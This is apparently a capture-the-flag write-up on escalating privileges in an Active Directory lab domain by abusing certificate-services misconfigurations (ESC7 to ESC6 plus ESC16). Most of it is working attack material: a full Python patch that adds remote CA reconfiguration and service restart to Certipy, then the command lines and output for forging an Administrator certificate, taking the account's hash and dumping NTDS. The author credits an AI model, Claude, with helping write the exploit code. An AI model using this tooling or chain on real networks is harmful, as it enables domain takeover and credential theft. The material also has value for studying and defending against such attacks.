    [!] Vulnerabilities
      ESC7                              : User has dangerous permissions.
```

At first, it appears to be a simple ESC7, but it won't work.

Let's do some reminders :

- `ManageCertificates` (officer) -> approve/issue pending requests.
- `ManageCA` -> modify the CA configuration: `EditFlags`, `DisableExtensionList`, enabling/disabling templates...

The classic ESC7 method looks like this :

1. Enable `SubCA`
2. Request `SubCA`, which fails due to a lack of enrollment
3. Issue the request as an `officer`

This relies on forging a SAN and the `SubCA` template already permits a requester supplied SAN, so on a legacy DC this is enough. **But our DC is patched** and on a patched DC forging a `SAN` is no longer sufficient.

So instead of fighting with `SubCA`, we'll abuse `ManageCA` for what it really gives us: **the ability to reconfigure the CA**. We turn two global CA settings into our weapons :

- A check on the template/CA side : *is the SAN I provide actually taken into account?* -> **ESC6**
- A check on the KDC mapping side : *even if my SAN is accepted, does the DC map me to the forged account?* -> **ESC16**

Here, `ESC7` is not the final exploit - we'll use it to enable `ESC6` + `ESC16`, then enroll on the standard `User` template with a forged SAN.

> Note : because `SubCA` already allows a SAN, a pure SubCA route would only need `ESC16`. We need to enable `ESC6` specifically to go through the standard `User` template.

### ESC6 - Theory

In the `certipy find` output :

```console
User Specified SAN : Disabled
```

This means the `EDITF_ATTRIBUTESUBJECTALTNAME2` flag is not set on the CA. Consequently, when we enroll with a standard template like `User` the CA ignores/overwrites the SAN we provide and rebuilds the subject from AD then forging an identity is impossible.

Enabling ESC6 means setting this flag and once set, **any** template will honor an arbitrary SAN supplied in the request.

Without ESC6, our `-upn administrator` is simply discarded and we receive a certificate issued in our own name.

### ESC16 - Theory

By default, the CA embeds the SID of the authenticated requester into every certificate it issues.

The KDC's behavior is governed by `StrongCertificateBindingEnforcement` (`HKLM\SYSTEM\CurrentControlSet\Services\Kdc`):

- `0` = Disabled 
- `1` = Compatibility (current default)
- `2` = Full Enforcement

When the SID extension is **present**, it is authoritative - so even with ESC6 active and a certificate forged with `Administrator` as SAN, the cert still carries **our** SID:

- in **Compatibility (1)**, the KDC maps us to the SID owner
- in **Full Enforcement (2)**, the SID mismatch is rejected outright (`KDC_ERR_CERTIFICATE_MISMATCH`).

Either way, the forgery is neutralized.

ESC16 consists of adding the OID `1.3.6.1.4.1.311.25.2` to the CA's `DisableExtensionList`. As a result, no certificate issued by that CA contains the SID extension, so there is nothing for the KDC to validate.

In **Compatibility (1)** mode, a certificate lacking the SID extension falls back to implicit/weak mapping based on the UPN.

> Note : this only holds in Compatibility mode. In **Full Enforcement (2)**, a cert with no SID extension would be rejected, and you'd have to pivot to an explicit strong mapping (`altSecurityIdentities`) instead.

![alt text](gif/luntry.gif)

### ESC7 -> ESC6 + ESC16

Now, it's time for **exploitation**, we have `ManageCA` on the CA but we don't have a shell as **zodiacGMSA$**.

Then, we'll need to customize our Certipy in order to enable `ESC6` and `ESC16` via certipy remotely -  Claude could be able to help us a lot with that :))

The standard version of Certipy can read the CA configuration, but it cannot write to it - To enable ESC6, one previously needed shell access and the use of `certutil -setreg` on the DC

So (with the help of Claude of course), i modified and added the missing MS-CSRA write primitive, which makes the attack 100% remote without a shell required

`ManageCA` is precisely the right required to call it, so the gMSA can rewrite the CA policy remotely over DCOM/RPC

Here are the changes that need to be made to the code : 

- 1. Imports - (SAFEARRAY / BSTR / VARIANT / NDRPOINTER)

```python
# certipy/commands/ca.py (lines 21-32)

from impacket.dcerpc.v5.dcom.oaut import (
    BSTR,
    PSAFEARRAY,
    SAFEARRAYBOUND,
    VARIANT,
    VARENUM,
    SF_TYPE,
    varUnion,
)
from impacket.dcerpc.v5.dcomrt import DCOMANSWER, DCOMCALL, IRemUnknown, IRemUnknown2
from impacket.dcerpc.v5.dtypes import DWORD, LONG, LPWSTR, PBYTE, ULONG, WSTR
from impacket.dcerpc.v5.ndr import NDRPOINTER, NDRSTRUCT
```

- 2. Fix Impacket's VARIANT union

```python
# certipy/commands/ca.py (lines 57-64)

class PPSAFEARRAY(NDRPOINTER):
    """PSAFEARRAY is a pointer to SAFEARRAY, itself a unique pointer."""

    referent = (("Data", PSAFEARRAY),)

varUnion.union[VARENUM.VT_ARRAY] = ("parray", PPSAFEARRAY)
```
- 3. Declare the missing MS-CSRA write method 

```python
# certipy/commands/ca.py (lines 250-263)

class ICertAdminD2SetConfigEntry(DCOMCALL):
    """Set a persisted CA configuration entry through MS-CSRA."""

    opnum = 45
    structure = (
        ("pwszAuthority", LPWSTR),
        ("pwszNodePath", LPWSTR),
        ("pwszEntry", WSTR),
        ("pVariant", VARIANT),
    )


class ICertAdminD2SetConfigEntryResponse(DCOMANSWER):
    structure = (("ErrorCode", ULONG),)
```

- 4. Marshal the VARIANT value 

```python
# certipy/commands/ca.py (lines 610-642)

    @staticmethod
    def _config_variant(value: Union[int, List[str]]) -> VARIANT:
        """Build the VARIANT encodings used by the CA policy entries we edit."""
        variant = VARIANT(None, False)
        data = variant["Data"]
        if isinstance(value, int):
            data["clSize"] = 3
            data["vt"] = VARENUM.VT_I4
            data["_varUnion"]["tag"] = VARENUM.VT_I4
            data["_varUnion"]["lVal"] = value
            return variant

        # wireVARIANT.clSize is the structure size in 64-bit words.
        data["clSize"] = 3
        data["vt"] = VARENUM.VT_ARRAY | VARENUM.VT_BSTR
        data["_varUnion"]["tag"] = VARENUM.VT_ARRAY
        array = data["_varUnion"]["parray"]
        array["cDims"] = 1
        array["fFeatures"] = 0x0100  # FADF_BSTR
        array["cbElements"] = 4
        array["cLocks"] = 0
        array["uArrayStructs"]["tag"] = SF_TYPE.SF_BSTR
        strings = array["uArrayStructs"]["BstrStr"]
        strings["Size"] = len(value)
        for item in value:
            entry = BSTR()
            entry["Data"]["asData"] = item
            strings["aBstr"].append(entry)
        bound = SAFEARRAYBOUND()
        bound["cElements"] = len(value)
        bound["lLbound"] = 0
        array["rgsabound"].append(bound)
        return variant
```

- 5. Read / write wrappers 

```python
# certipy/commands/ca.py (lines 644-663)

    def get_config_entry(self, node: str, name: str) -> Any:
        request = ICertAdminD2GetConfigEntry()
        request["pwszAuthority"] = checkNullString(self.ca)
        request["pwszNodePath"] = checkNullString(node)
        request["pwszEntry"] = checkNullString(name)
        response = self.cert_admin2.request(request)
        return response["pVariant"]

    def set_config_entry(self, node: str, name: str, value: Union[int, List[str]]) -> bool:
        request = ICertAdminD2SetConfigEntry()
        request["pwszAuthority"] = checkNullString(self.ca)
        request["pwszNodePath"] = checkNullString(node)
        request["pwszEntry"] = checkNullString(name)
        request["pVariant"] = self._config_variant(value)
        response = self.cert_admin2.request(request)
        result = int(response["ErrorCode"])
        if result != 0:
            logging.error(f"SetConfigEntry for {name} failed: 0x{result:08x}")
            return False
        return True
```

- 6. Toggle ESC6 

```python
# certipy/commands/ca.py (lines 665-673)

    def toggle_esc6(self, enabled: bool) -> Optional[bool]:
        node = "PolicyModules\\CertificateAuthority_MicrosoftDefault.Policy"
        current = self.get_config_entry(node, "EditFlags")
        flags = int(current["_varUnion"]["lVal"])
        desired = (flags | 0x00040000) if enabled else (flags & ~0x00040000)
        if flags == desired:
            logging.info(f"ESC6 is already {'enabled' if enabled else 'disabled'}")
            return None
        return self.set_config_entry(node, "EditFlags", desired)
```

- 7. Toggle ESC16

```python
# certipy/commands/ca.py (lines 675-704)

    def toggle_esc16(self, enabled: bool) -> Optional[bool]:
        node = "PolicyModules\\CertificateAuthority_MicrosoftDefault.Policy"
        current = self.get_config_entry(node, "DisableExtensionList")
        variant_type = int(current["vt"])
        if variant_type == VARENUM.VT_BSTR:
            value = current["_varUnion"]["bstrVal"]["asData"]
            extensions = [item for item in value.split("\x00") if item]
        elif variant_type == VARENUM.VT_ARRAY | VARENUM.VT_BSTR:
            array = current["_varUnion"]["parray"]
            values = array["uArrayStructs"]["BstrStr"]["aBstr"]
            extensions = []
            for item in values:
                chars = item["Data"]["asData"]
                if isinstance(chars, str):
                    extension = chars.rstrip("\x00")
                else:
                    extension = "".join(chr(int(char)) for char in chars).rstrip("\x00")
                extensions.append(extension)
        else:
            raise ValueError(f"Unexpected DisableExtensionList VARIANT type: {variant_type}")
        oid = "1.3.6.1.4.1.311.25.2"
        updated = list(dict.fromkeys(x for x in extensions if x))
        if enabled and oid not in updated:
            updated.append(oid)
        elif not enabled:
            updated = [item for item in updated if item != oid]
        if updated == extensions:
            logging.info(f"ESC16 is already {'enabled' if enabled else 'disabled'}")
            return None
        return self.set_config_entry(node, "DisableExtensionList", updated)
```

- 8. Restart CertSvc remotely

```python
# certipy/commands/ca.py (lines 706-787)

    def restart_ca_service(self) -> bool:
        """Restart CertSvc so persisted policy changes become active."""
        dce = get_dce_rpc(
            scmr.MSRPC_UUID_SCMR,
            "\\pipe\\svcctl",
            self.target,
            timeout=self.timeout,
            dynamic=self.dynamic,
            auth_level_np=rpcrt.RPC_C_AUTHN_LEVEL_NONE,
        )
        if dce is None:
            logging.error("Could not connect to the Service Control Manager")
            return False
        manager = None
        service = None
        operation = "open SCM"
        try:
            manager = scmr.hROpenSCManagerW(
                dce, dwDesiredAccess=scmr.SC_MANAGER_CONNECT
            )["lpScHandle"]
            operation = "open CertSvc"
            service = scmr.hROpenServiceW(
                dce,
                manager,
                "CertSvc",
                dwDesiredAccess=scmr.SERVICE_STOP | scmr.SERVICE_START | scmr.SERVICE_QUERY_STATUS,
            )["lpServiceHandle"]

            operation = "query CertSvc status"
            status = scmr.hRQueryServiceStatus(dce, service)["lpServiceStatus"]
            if int(status["dwCurrentState"]) != scmr.SERVICE_STOPPED:
                operation = "stop CertSvc"
                scmr.hRControlService(dce, service, scmr.SERVICE_CONTROL_STOP)

            deadline = time.monotonic() + 30
            while time.monotonic() < deadline:
                operation = "wait for CertSvc to stop"
                status = scmr.hRQueryServiceStatus(dce, service)["lpServiceStatus"]
                if int(status["dwCurrentState"]) == scmr.SERVICE_STOPPED:
                    break
                time.sleep(0.5)
            else:
                logging.error("Timed out waiting for CertSvc to stop")
                return False

            try:
                operation = "start CertSvc"
                scmr.hRStartServiceW(dce, service)
            except Exception:
                operation = "confirm CertSvc start"
                status = scmr.hRQueryServiceStatus(dce, service)["lpServiceStatus"]
                if int(status["dwCurrentState"]) != scmr.SERVICE_RUNNING:
                    raise

            deadline = time.monotonic() + 30
            while time.monotonic() < deadline:
                operation = "wait for CertSvc to start"
                status = scmr.hRQueryServiceStatus(dce, service)["lpServiceStatus"]
                if int(status["dwCurrentState"]) == scmr.SERVICE_RUNNING:
                    # SCM reports RUNNING before the CA's DCOM endpoint is ready.
                    time.sleep(3)
                    logging.info("CertSvc restarted successfully")
                    return True
                time.sleep(0.5)

            logging.error("Timed out waiting for CertSvc to start")
            return False
        except Exception as e:
            logging.warning(f"Could not {operation} remotely: {e}")
            logging.warning("The CA settings were persisted but need a service restart to take effect")
            return False
        finally:
            if service is not None:
                try:
                    scmr.hRCloseServiceHandle(dce, service)
                except Exception:
                    pass
            if manager is not None:
                try:
                    scmr.hRCloseServiceHandle(dce, manager)
                except Exception:
                    pass
```

- 9. Dispatch in the ca entry point

```python
# certipy/commands/ca.py (lines 1909-1916)

    elif options.esc6 is not None:
        changed = ca.toggle_esc6(options.esc6 == "enable")
        if changed:
            ca.restart_ca_service()
    elif options.esc16 is not None:
        changed = ca.toggle_esc16(options.esc16 == "enable")
        if changed:
            ca.restart_ca_service()
```

- 10. Expose the CLI flags

```python
# certipy/commands/parsers/ca.py (lines 73-82)

    subparser.add_argument(
        "-esc6",
        choices=["enable", "disable"],
        help="Enable or disable ESC6 through the remote CA administration interface",
    )
    subparser.add_argument(
        "-esc16",
        choices=["enable", "disable"],
        help="Enable or disable ESC16 through the remote CA administration interface",
    )
```
![alt text](gif/claude_cat.gif)


With these in place, each ```certipy ca ... -esc6 enable / -esc16``` reads the current policy value via GetConfigEntry, flips it with SetConfigEntry and restarts CertSvc - fully remote, thanks to ManageCA

Ok let's start : 

```bash
./.venv/bin/certipy ca -ca 'Zodiac-DC01-CA' -u 'zodiacGMSA$@zodiac.keno' -aes '549...41' -target dc01.zodiac.keno -target-ip 10.253.16.5 -dc-host DC01.zodiac.keno -dc-ip 10.253.16.5 -esc6 enable
Certipy v5.1.0+zodiac - by Oliver Lyak (ly4k)

[*] CertSvc restarted successfully

./.venv/bin/certipy ca -ca 'Zodiac-DC01-CA' -u 'zodiacGMSA$@zodiac.keno' -aes '549...41' -target dc01.zodiac.keno -target-ip 10.253.16.5 -dc-host DC01.zodiac.keno -dc-ip 10.253.16.5 -esc16 enable
Certipy v5.1.0+zodiac - by Oliver Lyak (ly4k)

[*] CertSvc restarted successfully
```

We can verify it with `-debug`

```bash
./.venv/bin/certipy ca -ca 'Zodiac-DC01-CA' -u 'zodiacGMSA$@zodiac.keno' -aes '549...41' -target dc01.zodiac.keno -target-ip 10.253.16.5 -dc-host DC01.zodiac.keno -dc-ip 10.253.16.5 -esc16 enable -debug && ./.venv/bin/certipy ca -ca 'Zodiac-DC01-CA' -u 'zodiacGMSA$@zodiac.keno' -aes '549...41' -target dc01.zodiac.keno -target-ip 10.253.16.5 -dc-host DC01.zodiac.keno -dc-ip 10.253.16.5 -esc6 enable -debug

Certipy v5.1.0+zodiac - by Oliver Lyak (ly4k)

[+] Nameserver: '10.253.16.5'
[+] DC IP: '10.253.16.5'
[+] Source DC IP: None
[+] DC Host: 'DC01.zodiac.keno'
[+] Target IP: '10.253.16.5'
[+] Remote Name: 'dc01.zodiac.keno'
[+] Domain: 'ZODIAC.KENO'
[+] Username: 'ZODIACGMSA$'
[+] Trying to get DCOM connection for: '10.253.16.5'
[+] Checking for Kerberos ticket cache
[+] Getting TGT for 'ZODIACGMSA$'@'ZODIAC.KENO'
[+] Got TGT for 'ZODIACGMSA$'@'ZODIAC.KENO'
[+] Getting TGS for 'HOST/dc01.zodiac.keno'
[+] Got TGS for 'HOST/dc01.zodiac.keno'
[*] ESC16 is already enabled
Certipy v5.1.0+zodiac - by Oliver Lyak (ly4k)

[+] Nameserver: '10.253.16.5'
[+] DC IP: '10.253.16.5'
[+] Source DC IP: None
[+] DC Host: 'DC01.zodiac.keno'
[+] Target IP: '10.253.16.5'
[+] Remote Name: 'dc01.zodiac.keno'
[+] Domain: 'ZODIAC.KENO'
[+] Username: 'ZODIACGMSA$'
[+] Trying to get DCOM connection for: '10.253.16.5'
[+] Checking for Kerberos ticket cache
[+] Getting TGT for 'ZODIACGMSA$'@'ZODIAC.KENO'
[+] Got TGT for 'ZODIACGMSA$'@'ZODIAC.KENO'
[+] Getting TGS for 'HOST/dc01.zodiac.keno'
[+] Got TGS for 'HOST/dc01.zodiac.keno'
[*] ESC6 is already enabled
```
From here, there are various ways to obtain a certificate as `Administrator`, but we will show only one of them in this writeup

The gMSA cannot enroll in `User`, and its account object can't satisfy the `User` template. So we pivot to a domain user we control (julien.meyer) who can enroll in User directly - ESC6 then lets us overwrite the `SAN` with **administrator**

Verify `ESC6/ESC16` + Julien meyer rights 

```bash
certipy find -u 'julien.meyer@zodiac.keno' -p 'REDACTED' -target dc01.zodiac.keno -target-ip 10.253.16.5 -dc-ip 10.253.16.5 -stdout -vulnerable

Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*....
....
      Owner                             : ZODIAC.KENO\Administrators
      Access Rights
        Enroll                          : ZODIAC.KENO\Authenticated Users
        ManageCa                        : ZODIAC.KENO\Administrators
                                          ZODIAC.KENO\Domain Admins
                                          ZODIAC.KENO\Enterprise Admins
                                          ZODIAC.KENO\zodiacGMSA
        ManageCertificates              : ZODIAC.KENO\Administrators
                                          ZODIAC.KENO\Domain Admins
                                          ZODIAC.KENO\Enterprise Admins
                                          ZODIAC.KENO\zodiacGMSA
                                          ZODIAC.KENO\Julien Meyer
    [+] User Enrollable Principals      : ZODIAC.KENO\Authenticated Users
    [+] User ACL Principals             : ZODIAC.KENO\Julien Meyer
    [!] Vulnerabilities
      ESC6                              : Enrollee can specify SAN.
      ESC7                              : User has dangerous permissions.
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC6                              : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```
Ok nice ! 

```bash
certipy req -ca 'Zodiac-DC01-CA' -template 'User' -sid 'S-1-5-21-175356196-1599867514-1195351626-500' -upn 'administrator@zodiac.keno' -u 'julien.meyer@zodiac.keno' -p 'REDACTED' -target dc01.zodiac.keno -target-ip 10.253.16.5 -dc-ip 10.253.16.5 -dc-host dc01.zodiac.keno

Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 48
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@zodiac.keno'
[*] Certificate object SID is 'S-1-5-21-175356196-1599867514-1195351626-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```
> Note on `-sid` : ESC16 only removes the authoritative SID security extension (szOID_NTDS_CA_SECURITY_EXT, 1.3.6.1.4.1.311.25.2) - the one that would otherwise pin the certificate back to our SID and break the forgery. It does not help us positively map to Administrator. In Compatibility mode, a cert with no SID extension falls back to implicit UPN mapping, but that only works if the target account has a matching userPrincipalName - and the built-in Administrator has none. So we still have to supply the target's SID ourselves.

![alt text](images/lastpicture.png)

Grab the .ccache and dump NTDS ! 

```bash
certipy auth -pfx administrator.pfx -dc-ip 10.253.16.5

Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@zodiac.keno'
[*]     SAN URL SID: 'S-1-5-21-175356196-1599867514-1195351626-500'
[*] Using principal: 'administrator@zodiac.keno'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@zodiac.keno': aad3b435b51404eeaad3b435b51404ee:d2c...a1

export KRB5CCNAME=administrator.ccache && nxc smb DC01.zodiac.keno --use-kcache --kdcHost 10.253.16.5 --ntds --user 'DC01$'

SMB         DC01.zodiac.keno 445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         DC01.zodiac.keno 445    DC01             [+] ZODIAC.KENO\administrator from ccache (admin)
SMB         DC01.zodiac.keno 445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         DC01.zodiac.keno 445    DC01             DC01$:1001:aad3b435b51404eeaad3b435b51404ee:038...7e:::
SMB         DC01.zodiac.keno 445    DC01             [+] Dumped 1 NTDS hashes to /root/.nxc/logs/ntds/DC01_DC01.zodiac.keno_2026-12-04_192809.ntds of which 0 were added to the database
```
![alt text](gif/xt.gif)

If you have any questions, you can dm me on [twitter](https://x.com/ethicxz) or on discord at : 'ethicxz.'
